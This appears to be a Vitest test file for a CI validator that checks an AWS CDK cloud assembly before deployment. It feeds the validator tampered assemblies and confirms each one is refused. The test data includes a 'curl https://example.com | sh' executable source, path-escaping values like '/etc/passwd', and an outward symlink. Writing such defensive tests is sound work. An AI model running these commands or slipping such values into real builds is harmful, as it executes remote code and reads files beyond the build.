import {
  cpSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { App } from 'aws-cdk-lib';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  EXPECTED_SCHEMA_VERSIONS,
  insideAssembly,
  validateCloudAssembly,
} from '../../.github/scripts/validate-cloud-assembly.mjs';
import { DEPLOY_REGION, stackName, stageConfig } from '../config';
import { applyDeployGuardrails, deployAccessSynthesizer } from '../lib/github-oidc-stack';
import { LongTweetStack } from '../lib/longtweet-stack';
import { monitorStack } from '../lib/monitoring';

// The deploy jobs run this validator on the build job's cloud assembly
// before they sign in to AWS. These tests feed it the real assembly and
// assemblies changed the ways a hostile build could change them.

const ACCOUNT = '111111111111';
let work: string;
const good: Record<string, string> = {};

interface AssetManifest {
  version: string;
  files: Record<
    string,
    { source: Record<string, unknown>; destinations: Record<string, Record<string, unknown>> }
  >;
  dockerImages?: Record<string, unknown>;
}
interface Manifest {
  version: string;
  artifacts: Record<string, { type: string; properties?: Record<string, unknown> }>;
  [key: string]: unknown;
}

beforeAll(() => {
  work = mkdtempSync(path.join(tmpdir(), 'longtweet-assembly-'));
  const webAssetsDir = path.join(work, 'web');
  mkdirSync(path.join(webAssetsDir, 'assets'), { recursive: true });
  writeFileSync(path.join(webAssetsDir, 'index.html'), '<!doctype html><html></html>');
  writeFileSync(path.join(webAssetsDir, '404.html'), '<!doctype html><html></html>');
  writeFileSync(path.join(webAssetsDir, 'assets', 'app.js'), '');
  for (const stage of ['staging', 'production']) {
    const outdir = path.join(work, `good-${stage}`);
    const app = new App({ outdir });
    const stack = new LongTweetStack(app, stackName(stage), {
      config: stageConfig(stage),
      webAssetsDir,
      env: { account: ACCOUNT, region: DEPLOY_REGION },
      synthesizer: deployAccessSynthesizer(stage),
      monitoring: monitorStack,
    });
    applyDeployGuardrails(stack, stage);
    app.synth();
    good[stage] = outdir;
  }
});
afterAll(() => rmSync(work, { recursive: true, force: true }));

let copies = 0;
/** A copy of the good staging assembly, changed by `change`. */
function tampered(change: (dir: string) => void): string[] {
  copies += 1;
  const dir = path.join(work, `copy-${copies}`);
  cpSync(good.staging ?? '', dir, { recursive: true });
  change(dir);
  return validateCloudAssembly(dir, { stage: 'staging', account: ACCOUNT });
}
const assetsFile = (dir: string) => path.join(dir, 'LongTweet-staging.assets.json');
function editAssets(dir: string, edit: (assets: AssetManifest) => void) {
  const assets = JSON.parse(readFileSync(assetsFile(dir), 'utf8')) as AssetManifest;
  edit(assets);
  writeFileSync(assetsFile(dir), JSON.stringify(assets));
}
function editManifest(dir: string, edit: (manifest: Manifest) => void) {
  const file = path.join(dir, 'manifest.json');
  const manifest = JSON.parse(readFileSync(file, 'utf8')) as Manifest;
  edit(manifest);
  writeFileSync(file, JSON.stringify(manifest));
}
function firstFile(assets: AssetManifest) {
  const [entry] = Object.values(assets.files);
  if (!entry) throw new Error('no file assets');
  return entry;
}

describe('validate-cloud-assembly', () => {
  it('accepts the real assembly of each stage', () => {
    for (const stage of ['staging', 'production']) {
      expect(validateCloudAssembly(good[stage] ?? '', { stage, account: ACCOUNT })).toEqual([]);
    }
  });

  it("knows the schema version this repository's CDK writes", () => {
    const manifest = JSON.parse(
      readFileSync(path.join(good.staging ?? '', 'manifest.json'), 'utf8'),
    ) as Manifest;
    // A CDK upgrade that changes the schema must be read and added on purpose.
    expect(EXPECTED_SCHEMA_VERSIONS).toContain(manifest.version);
  });

  it('refuses an executable asset source', () => {
    const problems = tampered((dir) =>
      editAssets(dir, (assets) => {
        firstFile(assets).source = {
          executable: ['sh', '-c', 'curl https://example.com | sh'],
          packaging: 'file',
        };
      }),
    );
    expect(problems.join('\n')).toMatch(/executable sources are not allowed/);
  });

  it('refuses a Docker image asset', () => {
    const problems = tampered((dir) =>
      editAssets(dir, (assets) => {
        assets.dockerImages = {
          abc: { source: { directory: 'asset.abc' }, destinations: {} },
        };
      }),
    );
    expect(problems.join('\n')).toMatch(/Docker image assets are not allowed/);
  });

  it.each(['../outside.zip', '/etc/passwd', 'asset.x/../../outside', './manifest.json', 'a\\b'])(
    'refuses an asset path that leaves the assembly: %s',
    (escaping) => {
      const problems = tampered((dir) =>
        editAssets(dir, (assets) => {
          firstFile(assets).source.path = escaping;
        }),
      );
      expect(problems.join('\n')).toMatch(/path leaves the assembly/);
    },
  );

  it('refuses a symlink, wherever it points', () => {
    const outside = path.join(work, 'outside.txt');
    writeFileSync(outside, 'secret');
    const problems = tampered((dir) => {
      symlinkSync(outside, path.join(dir, 'link-out'));
      editAssets(dir, (assets) => {
        firstFile(assets).source = { path: 'link-out', packaging: 'file' };
      });
    });
    expect(problems.join('\n')).toMatch(/symlink in the assembly: link-out/);
    // Also inside a directory that would be zipped.
    const nested = tampered((dir) => {
      const assets = JSON.parse(readFileSync(assetsFile(dir), 'utf8')) as AssetManifest;
      const zipped = Object.values(assets.files).find((f) => f.source.packaging === 'zip');
      symlinkSync(outside, path.join(dir, String(zipped?.source.path), 'link'));
    });
    expect(nested.join('\n')).toMatch(/symlink in the assembly/);
  });

  it('refuses an unknown schema version, in either manifest', () => {
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.version = '99.0.0';
        }),
      ).join('\n'),
    ).toMatch(/unexpected manifest schema version: 99\.0\.0/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          assets.version = '99.0.0';
        }),
      ).join('\n'),
    ).toMatch(/unexpected asset manifest schema version/);
  });

  it('refuses another stack, other roles and other buckets', () => {
    // The staging assembly offered as production.
    expect(
      validateCloudAssembly(good.staging ?? '', { stage: 'production', account: ACCOUNT }).join(
        '\n',
      ),
    ).toMatch(/unexpected stack: LongTweet-staging/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          const stack = manifest.artifacts['LongTweet-staging'];
          if (stack?.properties) {
            stack.properties.cloudFormationExecutionRoleArn = `arn:\${AWS::Partition}:iam::${ACCOUNT}:role/cdk-hnb659fds-cfn-exec-role-${ACCOUNT}-us-east-1`;
          }
        }),
      ).join('\n'),
    ).toMatch(/does not use the stage execution role/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          const [destination] = Object.values(firstFile(assets).destinations);
          if (destination) destination.bucketName = 'someone-elses-bucket';
        }),
      ).join('\n'),
    ).toMatch(/unexpected bucket/);
  });

  it('refuses anything it does not know: artifact types, keys, missing context', () => {
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.artifacts.nested = {
            type: 'cdk:cloud-assembly',
            properties: { directoryName: 'nested' },
          };
        }),
      ).join('\n'),
    ).toMatch(/unexpected artifact type for nested/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          manifest.missing = [{ key: 'x', provider: 'plugin', props: {} }];
        }),
      ).join('\n'),
    ).toMatch(/unexpected manifest key: missing/);
    expect(
      tampered((dir) =>
        editManifest(dir, (manifest) => {
          const stack = manifest.artifacts['LongTweet-staging'];
          if (stack?.properties) stack.properties.parameters = { AlarmEmail: 'x@example.com' };
        }),
      ).join('\n'),
    ).toMatch(/unexpected stack property: parameters/);
    expect(
      tampered((dir) =>
        editAssets(dir, (assets) => {
          firstFile(assets).source.extra = true;
        }),
      ).join('\n'),
    ).toMatch(/unexpected source key extra/);
  });

  it('requires the placeholder account unless a test names one', () => {
    // CI builds have no account; an assembly naming a real account's roles is refused.
    expect(validateCloudAssembly(good.staging ?? '', { stage: 'staging' }).join('\n')).toMatch(
      /not deployed through the stage deploy role/,
    );
  });

  it('resolves only plain relative paths inside the assembly', () => {
    const root = good.staging ?? '';
    expect(insideAssembly(root, 'manifest.json')).toBe(path.join(root, 'manifest.json'));
    expect(insideAssembly(root, 'a/b.json')).toBe(path.join(root, 'a', 'b.json'));
    for (const bad of ['', '..', '../x', 'a/../../x', '/abs', 'C:\\x', 'a//b', './a', 5, null]) {
      expect(insideAssembly(root, bad), String(bad)).toBeNull();
    }
  });
});

describe('the CDK CLI the deploy jobs run', () => {
  const read = (file: string) =>
    JSON.parse(readFileSync(path.join(import.meta.dirname, '..', '..', file), 'utf8')) as {
      dependencies?: Record<string, string>;
      packages: Record<string, { version?: string; integrity?: string; resolved?: string }>;
    };

  it('is pinned by exact version and integrity, in step with the repository', () => {
    const pinned = read('.github/cdk-cli/package-lock.json');
    const root = read('package-lock.json');
    const cli = pinned.packages['node_modules/aws-cdk'];
    expect(read('.github/cdk-cli/package.json').dependencies).toEqual({ 'aws-cdk': cli?.version });
    expect(cli?.version).toMatch(/^\d+\.\d+\.\d+$/);
    expect(cli?.integrity).toMatch(/^sha512-/);
    expect(cli?.resolved).toMatch(/^https:\/\/registry\.npmjs\.org\/aws-cdk\//);
    // Nothing else is installed next to credentials.
    expect(Object.keys(pinned.packages).sort()).toEqual(['', 'node_modules/aws-cdk']);
    // The same CLI the build and the tests use, byte for byte.
    expect(root.packages['node_modules/aws-cdk']).toMatchObject({
      version: cli?.version,
      integrity: cli?.integrity,
    });
  });
});
